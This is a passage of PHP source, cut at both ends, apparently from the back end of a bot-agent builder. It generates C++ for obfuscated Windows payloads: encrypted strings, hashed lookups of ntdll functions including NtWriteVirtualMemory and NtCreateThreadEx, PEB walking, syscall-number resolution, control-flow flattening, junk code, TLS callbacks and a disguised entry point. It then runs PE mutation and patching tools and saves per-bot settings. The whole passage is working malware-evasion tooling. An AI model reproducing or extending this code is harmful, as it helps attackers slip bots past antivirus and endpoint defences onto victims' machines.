        $decAssign = 'o[i] = static_cast<char>(static_cast<unsigned char>((static_cast<unsigned char>(x.e[i]) ^ static_cast<unsigned char>(' . $encC . ')) - static_cast<unsigned char>(K)));';
        $litW = 'e[i] = static_cast<wchar_t>((s[i] + static_cast<wchar_t>(K)) ^ static_cast<wchar_t>(' . $encW . '));';
        $decW = 'o[i] = static_cast<wchar_t>((x.e[i] ^ static_cast<wchar_t>(' . $encW . ')) - static_cast<wchar_t>(K));';
    } else {
        $encC = '((K + i * ' . $mix . 'u) ^ 0x5Au) & 0xFFu';
        $encW = '((K + i * ' . $mix . 'u) ^ 0x5Au) & 0xFFFFu';
        $litAssign = 'e[i] = static_cast<char>((static_cast<unsigned char>(s[i]) - static_cast<unsigned char>(K)) ^ static_cast<unsigned char>(' . $encC . '));';
        $decAssign = 'o[i] = static_cast<char>(static_cast<unsigned char>((static_cast<unsigned char>(x.e[i]) ^ static_cast<unsigned char>(' . $encC . ')) + static_cast<unsigned char>(K)));';
        $litW = 'e[i] = static_cast<wchar_t>((s[i] - static_cast<wchar_t>(K)) ^ static_cast<wchar_t>(' . $encW . '));';
        $decW = 'o[i] = static_cast<wchar_t>((x.e[i] ^ static_cast<wchar_t>(' . $encW . ')) + static_cast<wchar_t>(K));';
    }
    if ($mba === 0) {
        $mbaBody = 'x ^= a; x += b; x = (x << 7) | (x >> 25); x ^= (x >> 3); return x ^ a;';
    } elseif ($mba === 1) {
        $mbaBody = 'x += a; x ^= b; x = (x >> 5) | (x << 27); x += (x << 2); return x ^ b;';
    } elseif ($mba === 2) {
        $mbaBody = 'x = ~x + a; x ^= b; x = (x << 9) | (x >> 23); return x + a;';
    } elseif ($mba === 3) {
        $mbaBody = 'x -= a; x ^= (x << 3); x += b; return ~x;';
    } else {
        $mbaBody = 'x ^= a + b; x = (x << 13) | (x >> 19); x += a; return x ^ (x >> 7);';
    }
    $body = <<<HDR
#pragma once
#include <cstddef>
#include <string>
#ifndef OBF_KEY
#define OBF_KEY {$key}
#endif
#ifdef __GNUC__
#define OBF_INLINE __attribute__((always_inline)) inline
#else
#define OBF_INLINE __forceinline
#endif
template<unsigned K, size_t N>
struct AgentObfLit {
    char e[N];
    constexpr AgentObfLit(const char (&s)[N]) : e{} {
        for (size_t i = 0; i < N; ++i) {
            {$litAssign}
        }
    }
};
template<unsigned K, size_t N>
OBF_INLINE std::string agent_obf_dec(const AgentObfLit<K, N>& x) {
    std::string o(N ? N - 1 : 0, '\\0');
    for (size_t i = 0; i + 1 < N; ++i) {
        {$decAssign}
    }
    return o;
}
template<unsigned K, size_t N>
struct AgentObfW {
    wchar_t e[N];
    constexpr AgentObfW(const wchar_t (&s)[N]) : e{} {
        for (size_t i = 0; i < N; ++i) {
            {$litW}
        }
    }
};
template<unsigned K, size_t N>
OBF_INLINE std::wstring agent_obf_decw(const AgentObfW<K, N>& x) {
    std::wstring o(N ? N - 1 : 0, L'\\0');
    for (size_t i = 0; i + 1 < N; ++i) {
        {$decW}
    }
    return o;
}
#if {$obfOn}
#define OBFS(s) agent_obf_dec(AgentObfLit<OBF_KEY, sizeof(s)>(s))
#define OBFSW(s) agent_obf_decw(AgentObfW<OBF_KEY, sizeof(s) / sizeof(wchar_t)>(s))
#else
#define OBFS(s) std::string(s)
#define OBFSW(s) std::wstring(s)
#endif
OBF_INLINE unsigned agent_obf_mba(unsigned x) {
    const unsigned a = 0x{$k0}u, b = 0x{$k1}u;
    {$mbaBody}
}

HDR;
    $body = str_replace('\\0', '\0', $body);
    return @file_put_contents($destPath, $body) !== false;
}

function bot_agent_u32($n): int {
    return unpack('V', pack('V', $n & 0xFFFFFFFF))[1];
}

function bot_agent_name_hash(string $name, int $kind, int $init): int {
    $h = bot_agent_u32($init);
    $n = strlen($name);
    for ($i = 0; $i < $n; $i++) {
        $c = ord($name[$i]);
        if ($kind === 1) {
            $h = bot_agent_u32($c + (($h << 6) + ($h << 16) - $h));
        } elseif ($kind === 2) {
            $h = bot_agent_u32($h ^ $c);
            $h = bot_agent_u32($h * 16777619);
        } elseif ($kind === 3) {
            $h = bot_agent_u32($h ^ $c);
            $h = bot_agent_u32(($h << 7) | (($h >> 25) & 0x7F));
            $h = bot_agent_u32($h + 0x9E3779B9);
        } else {
            $h = bot_agent_u32(($h << 5) + $h + $c);
        }
    }
    return $h === 0 ? 1 : $h;
}

function bot_agent_oep_magic(string $seedHex): int {
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '1';
    $h = hash('sha256', $seedHex . ':oepmag', true);
    $m = unpack('V', substr($h, 0, 4))[1];
    return $m !== 0 ? ($m & 0xFFFFFFFF) : 0x51A3C70D;
}

function bot_agent_write_morph_rt(string $destPath, string $seedHex, array $morph): bool {
    $morph = bot_agent_morph_normalize($morph);
    $dir = dirname($destPath);
    if (!is_dir($dir) && !@mkdir($dir, 0755, true) && !is_dir($dir)) {
        return false;
    }
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '1';
    $rt = hash('sha256', $seedHex . ':rtk', true);
    $k0 = unpack('V', substr($rt, 0, 4))[1];
    if ($k0 === 0) {
        $k0 = 0xA33F1C19;
    }
    $k1 = unpack('V', substr($rt, 4, 4))[1] | 1;
    $k2 = unpack('V', substr($rt, 8, 4))[1];
    if ($k2 === 0) {
        $k2 = 0x51ED6D0F;
    }
    $kind = unpack('V', substr($rt, 12, 4))[1] % 5;
    $pref = unpack('V', substr($rt, 16, 4))[1] % 4;
    $decoy = unpack('V', substr($rt, 20, 4))[1] % 4;
    $magic = bot_agent_oep_magic($seedHex);
    $hk = unpack('V', substr($rt, 24, 4))[1] % 4;
    $hinit = unpack('V', substr($rt, 28, 4))[1];
    if ($hinit === 0) {
        $hinit = 0x811C9DC5;
    }
    $gad = hash('sha256', $seedHex . ':gad', true);
    $gx = unpack('C', $gad[0])[1];
    if ($gx === 0) {
        $gx = 0x5A;
    }
    $ix = unpack('C', $gad[1])[1];
    if ($ix === 0) {
        $ix = 0x3C;
    }
    $sx = unpack('C', $gad[2])[1];
    if ($sx === 0) {
        $sx = 0x69;
    }
    $apis = [
        'NtAllocateVirtualMemory',
        'NtFreeVirtualMemory',
        'NtProtectVirtualMemory',
        'NtDelayExecution',
        'NtWaitForSingleObject',
        'NtClose',
        'NtTerminateProcess',
        'NtCreateFile',
        'NtReadFile',
        'NtWriteFile',
        'NtQueryAttributesFile',
        'NtSetInformationFile',
        'NtQueryInformationFile',
        'NtWriteVirtualMemory',
        'NtCreateThreadEx',
    ];
    $body = "// auto-generated runtime morph — do not edit\n"
        . '#define MORPH_RT_K0 0x' . dechex($k0) . "u\n"
        . '#define MORPH_RT_K1 0x' . dechex($k1) . "u\n"
        . '#define MORPH_RT_K2 0x' . dechex($k2) . "u\n"
        . '#define MORPH_RT_KIND ' . $kind . "\n"
        . '#define MORPH_RT_PREF ' . $pref . "\n"
        . '#define MORPH_RT_DECOY ' . $decoy . "\n"
        . '#define MORPH_OEP_MAGIC 0x' . dechex($magic) . "u\n"
        . '#define MORPH_H_KIND ' . $hk . "\n"
        . '#define MORPH_H_INIT 0x' . dechex($hinit) . "u\n"
        . '#define MORPH_H_NTDLL 0x' . dechex(bot_agent_name_hash('ntdll.dll', $hk, $hinit)) . "u\n"
        . '#define MORPH_GX 0x' . dechex($gx) . "u\n"
        . '#define MORPH_G0 0x' . dechex(0x0F ^ $gx) . "u\n"
        . '#define MORPH_G1 0x' . dechex(0x05 ^ $gx) . "u\n"
        . '#define MORPH_G2 0x' . dechex(0xC3 ^ $gx) . "u\n"
        . '#define MORPH_IX 0x' . dechex($ix) . "u\n"
        . '#define MORPH_I0 0x' . dechex(0xFF ^ $ix) . "u\n"
        . '#define MORPH_I1 0x' . dechex(0xD3 ^ $ix) . "u\n"
        . '#define MORPH_I2 0x' . dechex(0xC3 ^ $ix) . "u\n"
        . '#define MORPH_SX 0x' . dechex($sx) . "u\n"
        . '#define MORPH_S0 0x' . dechex(0x4C ^ $sx) . "u\n"
        . '#define MORPH_S1 0x' . dechex(0x8B ^ $sx) . "u\n"
        . '#define MORPH_S2 0x' . dechex(0xD1 ^ $sx) . "u\n"
        . '#define MORPH_S3 0x' . dechex(0xB8 ^ $sx) . "u\n";
    foreach ($apis as $api) {
        $body .= '#define H_' . $api . ' 0x' . dechex(bot_agent_name_hash($api, $hk, $hinit)) . "u\n";
    }
    $sys = hash('sha256', $seedHex . ':sys', true);
    $ok = unpack('v', substr($sys, 0, 2))[1];
    if ($ok < 256) {
        $ok ^= 0x5A00;
    }
    $enc = static function (int $v) use ($ok): string {
        return '0x' . dechex($v ^ $ok) . 'u';
    };
    $listKind = unpack('C', $sys[2])[1] % 3;
    $nameLeaf = unpack('C', $sys[4])[1] % 2;
    $pebVia = unpack('C', $sys[5])[1] % 2;
    $expKind = unpack('C', $sys[6])[1] % 3;
    $strides = [3, 5, 7, 9, 11, 13];
    $expStride = $strides[unpack('C', $sys[7])[1] % 6];
    $ssnKind = unpack('C', $sys[8])[1] % 4;
    $ssnSpan = 10 + (unpack('C', $sys[9])[1] % 19);
    $ssnStep = (unpack('C', $sys[10])[1] & 1) ? 32 : 16;
    $scanKind = unpack('C', $sys[11])[1] % 3;
    $scanHit = unpack('C', $sys[12])[1] % 3;
    $gateKind = unpack('C', $sys[13])[1] % 2;
    $listOff = [0x10, 0x20, 0x30][$listKind];
    if ($listKind === 0) {
        $baseOff = 0x30;
        $baseName = 0x58;
        $fullName = 0x48;
    } elseif ($listKind === 1) {
        $baseOff = 0x20;
        $baseName = 0x48;
        $fullName = 0x38;
    } else {
        $baseOff = 0x10;
        $baseName = 0x38;
        $fullName = 0x28;
    }
    $nameOff = $nameLeaf ? $fullName : $baseName;
    $walkOff = (unpack('C', $sys[3])[1] % 2) ? 8 : 0;
    $body .= '#define MORPH_OK 0x' . dechex($ok) . "u\n"
        . '#define MORPH_GS ' . $enc(0x60) . "\n"
        . '#define MORPH_TEB ' . $enc(0x30) . "\n"
        . '#define MORPH_TEBPEB ' . $enc(0x60) . "\n"
        . '#define MORPH_OFF_LDR ' . $enc(0x18) . "\n"
        . '#define MORPH_OFF_LIST ' . $enc($listOff) . "\n"
        . '#define MORPH_OFF_BASE ' . $enc($baseOff) . "\n"
        . '#define MORPH_OFF_NAME ' . $enc($nameOff) . "\n"
        . '#define MORPH_OFF_WALK ' . $enc($walkOff) . "\n"
        . '#define MORPH_OFF_IMG ' . $enc(0x10) . "\n"
        . '#define MORPH_PEB_VIA ' . $pebVia . "\n"
        . '#define MORPH_NAME_LEAF ' . $nameLeaf . "\n"
        . '#define MORPH_EXP_KIND ' . $expKind . "\n"
        . '#define MORPH_EXP_STRIDE ' . $expStride . "\n"
        . '#define MORPH_SSN_KIND ' . $ssnKind . "\n"
        . '#define MORPH_SSN_SPAN ' . $ssnSpan . "\n"
        . '#define MORPH_SSN_STEP ' . $ssnStep . "\n"
        . '#define MORPH_SCAN_KIND ' . $scanKind . "\n"
        . '#define MORPH_SCAN_HIT ' . $scanHit . "\n"
        . '#define MORPH_GATE_KIND ' . $gateKind . "\n";
    return @file_put_contents($destPath, $body) !== false;
}

function bot_agent_write_morph_code(string $destPath, string $seedHex, array $morph): bool {
    $morph = bot_agent_morph_normalize($morph);
    $on = !empty($morph['obfuscate']) || !empty($morph['mutation']);
    $dir = dirname($destPath);
    if (!is_dir($dir) && !@mkdir($dir, 0755, true) && !is_dir($dir)) {
        return false;
    }
    if (!$on) {
        $body = "extern \"C\" unsigned agent_morph_cfg(unsigned x){ return x; }\n";
        return @file_put_contents($destPath, $body) !== false;
    }
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '1';
    $rng = hexdec(substr($seedHex . 'ffff', 0, 8));
    $lv = bot_agent_morph_level($morph, 'obf_level');
    $nBase = [10, 18, 28][$lv - 1];
    $nSpan = [8, 14, 20][$lv - 1];
    $n = $nBase + ($rng % $nSpan);
    $order = range(0, $n - 1);
    for ($i = $n - 1; $i > 0; $i--) {
        $rng = ($rng * 1103515245 + 12345) & 0x7FFFFFFF;
        $j = $rng % ($i + 1);
        $tmp = $order[$i];
        $order[$i] = $order[$j];
        $order[$j] = $tmp;
    }
    $lines = [];
    $lines[] = '// auto-generated control-flow flatten — do not edit';
    $lines[] = '#ifdef __GNUC__';
    $lines[] = '#define CFG_NOINLINE __attribute__((noinline, noclone))';
    $lines[] = '#else';
    $lines[] = '#define CFG_NOINLINE __declspec(noinline)';
    $lines[] = '#endif';
    $ops = [];
    for ($i = 0; $i < $n; $i++) {
        $st = (int)$order[$i];
        $nx = (int)$order[($i + 1) % $n];
        $k = ($rng + $i * 2654435761) & 0xFFFFFFFF;
        $op = ($i + $rng) % 5;
        $rot = 3 + (($rng + $i) % 11);
        if ($op === 0) {
            $bodyOp = 'x ^= 0x' . dechex($k) . 'u;';
        } elseif ($op === 1) {
            $bodyOp = 'x += 0x' . dechex($k) . 'u;';
        } elseif ($op === 2) {
            $bodyOp = 'x = (x << ' . $rot . ') | (x >> ' . (32 - $rot) . '); x ^= 0x' . dechex($k) . 'u;';
        } elseif ($op === 3) {
            $bodyOp = 'if ((x & 1u) != 0u) { x += 0x' . dechex($k) . 'u; } else { x ^= 0x' . dechex($k ^ 0xA5) . 'u; }';
        } else {
            $bodyOp = 'x = ~x + 0x' . dechex($k) . 'u;';
        }
        $ops[] = ['st' => $st, 'nx' => $nx, 'op' => $bodyOp];
    }
    $style = (int)(($rng >> 1) % 3);
    $lines[] = 'extern "C" CFG_NOINLINE unsigned agent_morph_cfg(unsigned x){';
    if ($style === 2) {
        $tab = [];
        foreach ($order as $ov) {
            $tab[] = ((int)$ov) . 'u';
        }
        $lines[] = '    static const unsigned tab[' . $n . '] = { ' . implode(', ', $tab) . ' };';
        $lines[] = '    unsigned p = 0u;';
        $lines[] = '    for (unsigned i = 0; i < ' . $n . 'u; ++i){';
        $lines[] = '        const unsigned s = tab[p];';
        foreach ($ops as $i => $item) {
            $kw = $i === 0 ? '        if' : '        else if';
            $lines[] = $kw . '(s == ' . $item['st'] . 'u){ ' . $item['op'] . ' }';
        }
        $lines[] = '        p = (p + 1u + (x & 1u)) % ' . $n . 'u;';
        $lines[] = '    }';
    } else {
        $lines[] = '    unsigned s = ' . (int)$order[0] . 'u;';
        $lines[] = '    for (unsigned i = 0; i < ' . $n . 'u; ++i){';
        if ($style === 0) {
            $lines[] = '        switch (s){';
        }
        foreach ($ops as $i => $item) {
            $stmt = $item['op'] . ' s = ' . $item['nx'] . 'u;';
            if ($style === 1) {
                $kw = $i === 0 ? '        if' : '        else if';
                $lines[] = $kw . '(s == ' . $item['st'] . 'u){ ' . $stmt . ' }';
            } else {
                $lines[] = '        case ' . $item['st'] . ':';
                $lines[] = '            ' . $stmt . ' break;';
            }
        }
        if ($style === 1) {
            $lines[] = '        else { s = ' . (int)$order[0] . 'u; }';
        } else {
            $lines[] = '        default: s = ' . (int)$order[0] . 'u; break;';
            $lines[] = '        }';
        }
        $lines[] = '    }';
    }
    $lines[] = '    return x;';
    $lines[] = '}';
    return @file_put_contents($destPath, implode("\n", $lines) . "\n") !== false;
}

function bot_agent_write_morph_junk(string $projectDir, string $seedHex, ?string $destPath = null, array $morph = []): void {
    $morph = bot_agent_morph_normalize($morph);
    $runtimeOn = !empty($morph['runtime_morph']);
    $mutateOn = !empty($morph['mutation']);
    $obfOn = !empty($morph['obfuscate']);
    $tlsOn = !empty($morph['tls_callbacks']);
    $oepOn = $mutateOn || $obfOn;
    if ($oepOn) {
        $tlsOn = true;
    }
    $needBody = $runtimeOn || $mutateOn || $obfOn || $tlsOn;
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '';
    if ($seedHex === '') {
        $seedHex = bin2hex(random_bytes(4));
    }
    $seed32 = hexdec(substr($seedHex, 0, 8));
    $path = $destPath ?: ($projectDir . DIRECTORY_SEPARATOR . 'src' . DIRECTORY_SEPARATOR . 'morph_junk.cpp');
    $dir = dirname($path);
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    if (!$needBody) {
        $body = "// auto-generated morph stub — morph off\n"
            . "extern \"C\" void agent_morph_junk_touch(void) {}\n"
            . "extern \"C\" void agent_morph_scatter(unsigned) {}\n"
            . "extern \"C\" unsigned agent_morph_mix(unsigned v) { return v; }\n";
        @file_put_contents($path, $body);
        return;
    }

    $lv = bot_agent_morph_level($morph, 'morph_level');
    $bufSize = [256, 384, 640][$lv - 1] + (($seed32 >> 3) & [0x7F, 0xFF, 0x1FF][$lv - 1]);
    $fnCount = [3, 5, 8][$lv - 1] + ($seed32 % [3, 5, 6][$lv - 1]);
    $lines = [];
    $lines[] = '// auto-generated morph — do not edit';
    $lines[] = '#ifdef __GNUC__';
    $lines[] = '#define MORPH_NOINLINE __attribute__((noinline)) __attribute__((noclone))';
    $lines[] = '#define MORPH_USED __attribute__((used))';
    $lines[] = '#else';
    $lines[] = '#define MORPH_NOINLINE __declspec(noinline)';
    $lines[] = '#define MORPH_USED';
    $lines[] = '#endif';
    $lines[] = 'static volatile unsigned char agent_morph_buf[' . $bufSize . '];';
    $lines[] = 'static volatile unsigned morph_acc = 0x' . dechex($seed32 & 0xFFFFFFFF) . 'u;';
    $lines[] = 'static volatile unsigned morph_ctr = 0x' . dechex(($seed32 ^ 0xA5A5A5A5) & 0xFFFFFFFF) . 'u;';
    $lines[] = 'static volatile int morph_inited = 0;';

    for ($i = 0; $i < $fnCount; $i++) {
        foreach (bot_agent_morph_fn_body($i, $seed32) as $ln) {
            $lines[] = $ln;
        }
    }

    $initBytes = [];
    for ($i = 0; $i < $bufSize; $i++) {
        $initBytes[] = (($seed32 + $i * 7919) ^ ($i * 31)) & 0xFF;
    }
    $lines[] = 'static MORPH_NOINLINE void morph_init_buf(void){';
    $chunks = array_chunk($initBytes, 16);
    foreach ($chunks as $ci => $ch) {
        $parts = [];
        foreach ($ch as $j => $byte) {
            $idx = $ci * 16 + $j;
            $parts[] = 'agent_morph_buf[' . $idx . ']=' . $byte;
        }
        $lines[] = '    ' . implode('; ', $parts) . ';';
    }
    $lines[] = '}';

    $lines[] = 'extern "C" unsigned agent_morph_mix(unsigned v){';
    for ($i = 0; $i < $fnCount; $i++) {
        $lines[] = '    v = morph_fn_' . $i . '(v);';
    }
    $lines[] = '    return v ^ morph_acc;';
    $lines[] = '}';

    $lcgMul = [1103515245, 214013, 1664525][$seed32 % 3];
    $lcgAdd = [12345, 2531011, 1013904223][$seed32 % 3];
    $fwd = ($seed32 & 1) === 0;
    $sc = (int)(($seed32 >> 4) % 4);
    $lines[] = 'extern "C" void agent_morph_scatter(unsigned tick){';
    $lines[] = '    if(!morph_inited){ morph_init_buf(); morph_inited=1; }';
    $lines[] = '    unsigned s = tick ^ morph_acc ^ morph_ctr;';
    if ($sc === 1) {
        $lines[] = '    for(unsigned i=0;i<sizeof(agent_morph_buf);++i){';
        $lines[] = '        s += ' . $lcgAdd . 'u; s ^= s << 7; s ^= s >> 9;';
        $lines[] = '        agent_morph_buf[i] = (unsigned char)(agent_morph_buf[i] + (unsigned char)s);';
        $lines[] = '        morph_acc ^= agent_morph_buf[i];';
        $lines[] = '    }';
    } elseif ($sc === 2) {
        $off = 1 + ($seed32 % 17);
        $lines[] = '    const unsigned n = (unsigned)sizeof(agent_morph_buf);';
        $lines[] = '    for(unsigned i=0;i<n;++i){';
        $lines[] = '        s = s * ' . $lcgMul . 'u + ' . $lcgAdd . 'u;';
        $lines[] = '        unsigned j = (i + ' . $off . 'u) % n;';
        $lines[] = '        unsigned char t = agent_morph_buf[i];';
        $lines[] = '        agent_morph_buf[i] = agent_morph_buf[j] ^ (unsigned char)(s >> 16);';
        $lines[] = '        agent_morph_buf[j] = (unsigned char)(t + (unsigned char)s);';
        $lines[] = '        morph_acc += t;';
        $lines[] = '    }';
    } elseif ($sc === 3) {
        $lines[] = '    for(unsigned i=0;i<sizeof(agent_morph_buf);++i){';
        $lines[] = '        s = s * ' . $lcgMul . 'u + ' . $lcgAdd . 'u;';
        $lines[] = '        unsigned char v = agent_morph_buf[i];';
        $lines[] = '        unsigned r = 1u + (s & 7u);';
        $lines[] = '        v = (unsigned char)((v << r) | (v >> (8u - r)));';
        $lines[] = '        agent_morph_buf[i] = v ^ (unsigned char)(s >> 8);';
        $lines[] = '        morph_acc += agent_morph_buf[i];';
        $lines[] = '    }';
    } elseif ($fwd) {
        $lines[] = '    for(unsigned i=0;i<sizeof(agent_morph_buf);++i){';
        $lines[] = '        s = s * ' . $lcgMul . 'u + ' . $lcgAdd . 'u;';
        $lines[] = '        agent_morph_buf[i] ^= (unsigned char)(s >> 16);';
        $lines[] = '        morph_acc += agent_morph_buf[i];';
        $lines[] = '    }';
    } else {
        $lines[] = '    for(unsigned i=sizeof(agent_morph_buf); i-- > 0u;){';
        $lines[] = '        s = s * ' . $lcgMul . 'u + ' . $lcgAdd . 'u;';
        $lines[] = '        agent_morph_buf[i] ^= (unsigned char)(s >> 16);';
        $lines[] = '        morph_acc += agent_morph_buf[i];';
        $lines[] = '    }';
    }
    for ($i = 0; $i < $fnCount; $i++) {
        $lines[] = '    morph_ctr = morph_fn_' . $i . '(morph_ctr ^ s);';
    }
    $lines[] = '}';

    $lines[] = 'extern "C" unsigned agent_morph_cfg(unsigned);';
    $lines[] = 'extern "C" void agent_fam_touch(void);';
    $lines[] = 'extern "C" void agent_morph_junk_touch(void){';
    $lines[] = '    agent_fam_touch();';
    $lines[] = '    agent_morph_scatter((unsigned)GetTickCount());';
    $lines[] = '    (void)agent_morph_mix(morph_ctr);';
    $lines[] = '    (void)agent_morph_cfg(morph_ctr);';
    $lines[] = '}';

    $gateMagic = ($seed32 ^ 0x6D0F51ED) | 1;
    $lines[] = 'static volatile unsigned morph_gate = 0;';

    if ($oepOn && !empty($morph['custom_entry'])) {
        $n = 7 + ($seed32 % 5);
        $order = range(0, $n - 1);
        $rng = $seed32;
        for ($i = $n - 1; $i > 0; $i--) {
            $rng = ($rng * 1103515245 + 12345) & 0x7FFFFFFF;
            $j = $rng % ($i + 1);
            $tmp = $order[$i];
            $order[$i] = $order[$j];
            $order[$j] = $tmp;
        }
        $st0 = (int)$order[0];
        $stGo = (int)$order[$n - 1];
        $stMix = (int)$order[1];
        $lines[] = 'extern "C" int WinMainCRTStartup(void);';
        $lines[] = 'typedef int (*morph_crt_fn)(void);';
        $lines[] = 'static MORPH_NOINLINE morph_crt_fn morph_resolve_crt(void){';
        $lines[] = '    volatile unsigned s = ' . $st0 . 'u;';
        $lines[] = '    volatile unsigned acc = morph_acc ^ 0x' . dechex($seed32 & 0xFFFFFFFF) . 'u;';
        $lines[] = '    morph_crt_fn f = 0;';
        $lines[] = '    for(unsigned i=0;i<' . ($n + 3) . 'u && f==0;++i){';
        $lines[] = '        switch(s){';
        for ($i = 0; $i < $n; $i++) {
            $st = (int)$order[$i];
            $nx = (int)$order[($i + 1) % $n];
            $lines[] = '        case ' . $st . ':';
            if ($st === $stMix) {
                $lines[] = '            acc = agent_morph_mix(acc ^ morph_gate);';
                $lines[] = '            s = ' . $nx . 'u; break;';
            } elseif ($st === $stGo) {
                $lines[] = '            if(morph_gate == 0x' . dechex($gateMagic) . 'u || morph_gate == 0u){';
                $lines[] = '                f = &WinMainCRTStartup;';
                $lines[] = '            } else {';
                $lines[] = '                acc ^= morph_gate; s = ' . $stMix . 'u;';
                $lines[] = '            }';
                $lines[] = '            break;';
            } elseif ($i % 3 === 0) {
                $lines[] = '            acc ^= 0x' . dechex(($seed32 + $i * 0x9E3779B9) & 0xFFFFFFFF) . 'u; s = ' . $nx . 'u; break;';
            } else {
                $lines[] = '            acc = (acc << 5) | (acc >> 27); s = (acc & 1u) ? ' . $nx . 'u : ' . $stGo . 'u; break;';
            }
        }
        $lines[] = '        default: s = ' . $st0 . 'u; break;';
        $lines[] = '        }';
        $lines[] = '    }';
        $lines[] = '    if(f==0){ f = &WinMainCRTStartup; }';
        $lines[] = '    (void)acc;';
        $lines[] = '    return f;';
        $lines[] = '}';
        $lines[] = 'extern "C" void agent_oep_unlock(void);';
        $lines[] = 'extern "C" MORPH_USED int agent_morph_entry(void){';
        $lines[] = '    agent_oep_unlock();';
        $lines[] = '    if(morph_inited==0){ agent_morph_scatter(morph_acc); }';
        $lines[] = '    morph_crt_fn f = morph_resolve_crt();';
        $lines[] = '    return f ? f() : WinMainCRTStartup();';
        $lines[] = '}';
    }

    if ($tlsOn) {
        $tlsN = 2 + ($seed32 % 2);
        $sects = ['.CRT$XLB', '.CRT$XLC', '.CRT$XLD'];
        if (!$oepOn) {
            $lines[] = 'extern "C" void agent_oep_unlock(void);';
        }
        for ($i = 0; $i < $tlsN; $i++) {
            $kk = dechex(($seed32 + ($i + 1) * 0x9E3779B9) & 0xFFFFFFFF);
            $vis = ($i === 0) ? 'extern "C" MORPH_USED ' : 'static ';
            $lines[] = $vis . 'void NTAPI agent_tls_cb' . $i . '(PVOID h, DWORD reason, PVOID){';
            $lines[] = '    if(reason != 1u){ return; }';
            if ($i === 0) {
                $lines[] = '    agent_oep_unlock();';
            }
            $lines[] = '    volatile unsigned v = 0x' . $kk . 'u ^ (unsigned)(UINT_PTR)h;';
            $lines[] = '    v = agent_morph_mix(v ^ (unsigned)reason);';
            if ($i === 0) {
                $lines[] = '    morph_gate = 0x' . dechex($gateMagic) . 'u;';
                $lines[] = '    if(!morph_inited){ morph_init_buf(); morph_inited=1; }';
                $lines[] = '    agent_morph_scatter(v);';
            } elseif ($i === 1) {
                $lines[] = '    morph_acc ^= v;';
                $lines[] = '    morph_ctr += v ^ morph_gate;';
            } else {
                $lines[] = '    morph_acc += agent_morph_mix(v);';
            }
            $lines[] = '    (void)h;';
            $lines[] = '}';
            $sect = $sects[$i % count($sects)];
            $lines[] = '#ifdef __GNUC__';
            $lines[] = '__attribute__((used, section("' . $sect . '")))';
            $lines[] = 'static PIMAGE_TLS_CALLBACK agent_tls_slot' . $i . ' = agent_tls_cb' . $i . ';';
            $lines[] = '#else';
            $lines[] = '#pragma section("' . $sect . '", long, read)';
            $lines[] = '__declspec(allocate("' . $sect . '")) PIMAGE_TLS_CALLBACK agent_tls_slot' . $i . ' = agent_tls_cb' . $i . ';';
            $lines[] = '#endif';
        }
        $lines[] = '#ifdef _MSC_VER';
        $lines[] = '#pragma comment(linker, "/INCLUDE:_tls_used")';
        $lines[] = '#pragma comment(linker, "/INCLUDE:agent_tls_cb0")';
        $lines[] = '#endif';
    }

    $body = implode("\n", $lines) . "\n";
    @file_put_contents($path, $body);
}

function bot_agent_try_pepatch(string $exePath, ?callable $onProgress = null): bool {
    if (!is_file(__DIR__ . '/../app/build_runner.php')) {
        return false;
    }
    require_once __DIR__ . '/../app/build_runner.php';
    $root = build_caller_root(open_stats_pdo(false));
    if ($root === '' || !build_go_available()) {
        return false;
    }
    $go = build_go_bin();
    $cmd = [$go, 'run', './tools/pepatch', '--file', str_replace('\\', '/', $exePath)];
    $env = build_env_base();
    $cwd = $root;
    if ($onProgress) {
        $onProgress(['t' => 'step', 'step' => 'pepatch', 'pct' => 94, 'line' => 'pepatch']);
    }
    $res = bot_agent_run_cmd($cwd, $cmd, $env, 120);
    return !empty($res['ok']);
}

/**
 * @param array<string,int> $opts
 * @return array{ok:bool,error?:string,sha256?:string,log?:string}
 */
function bot_agent_apply_morph(string $exePath, array $opts, string $seedHex, ?callable $onProgress = null, bool $inPlace = false): array {
    $push = static function (array $evt) use ($onProgress): void {
        if ($onProgress) {
            $onProgress($evt);
        }
    };
    if (!is_file($exePath)) {
        return ['ok' => false, 'error' => 'missing_exe'];
    }
    $script = bot_agent_morph_script();
    $log = '';
    $wantPy = !empty($opts['mutation']) || !empty($opts['obfuscate'])
        || !empty($opts['runtime_morph']) || !empty($opts['tls_callbacks']);
    if ($wantPy) {
        if (!is_file($script)) {
            $log .= "[agent_morph] skipped — tools/agent_morph.py missing\n";
        } else {
            $py = bot_agent_python_ready();
            if ($py === '') {
                $log .= "[agent_morph] skipped — python3/pefile unavailable\n";
            } else {
                $args = [
                    $py,
                    $script,
                    '--in', $exePath,
                    '--out', $exePath,
                    '--seed', $seedHex,
                ];
                if (!empty($opts['obfuscate'])) {
                    $args[] = '--obfuscate';
                }
                if (!empty($opts['mutation'])) {
                    $args[] = '--mutate';
                }
                if (!empty($opts['runtime_morph'])) {
                    $args[] = '--runtime';
                }
                $args[] = '--morph-level';
                $args[] = (string)bot_agent_morph_level($opts, 'morph_level');
                $args[] = '--obf-level';
                $args[] = (string)bot_agent_morph_level($opts, 'obf_level');
                if (!empty($opts['mutation']) || !empty($opts['obfuscate'])) {
                    $args[] = '--oep';
                    $args[] = '--tls';
                } elseif (!empty($opts['tls_callbacks'])) {
                    $args[] = '--tls';
                }
                if ($inPlace) {
                    $args[] = '--no-sections';
                }
                $push(['t' => 'step', 'step' => 'morph', 'pct' => 92, 'line' => 'agent_morph.py']);
                $res = bot_agent_run_cmd(dirname($script), $args, bot_agent_build_env(), 90);
                $log .= "[agent_morph]\n" . ($res['output'] ?? '') . "\n";
                if (empty($res['ok'])) {
                    $log .= "[agent_morph] failed — keeping compiled exe\n";
                }
            }
        }
    }
    $hash = @hash_file('sha256', $exePath) ?: '';
    return ['ok' => true, 'sha256' => $hash, 'log' => $log];
}

function bot_agent_save_morph_opts(PDO $pdo, string $token, array $opts): void {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    if ($token === '') {
        return;
    }
    $json = json_encode(bot_agent_morph_normalize($opts), JSON_UNESCAPED_UNICODE);
    try {
        $pdo->prepare("UPDATE bots SET agent_morph_opts = ? WHERE token = ?")->execute([$json, $token]);
    } catch (Throwable $e) {
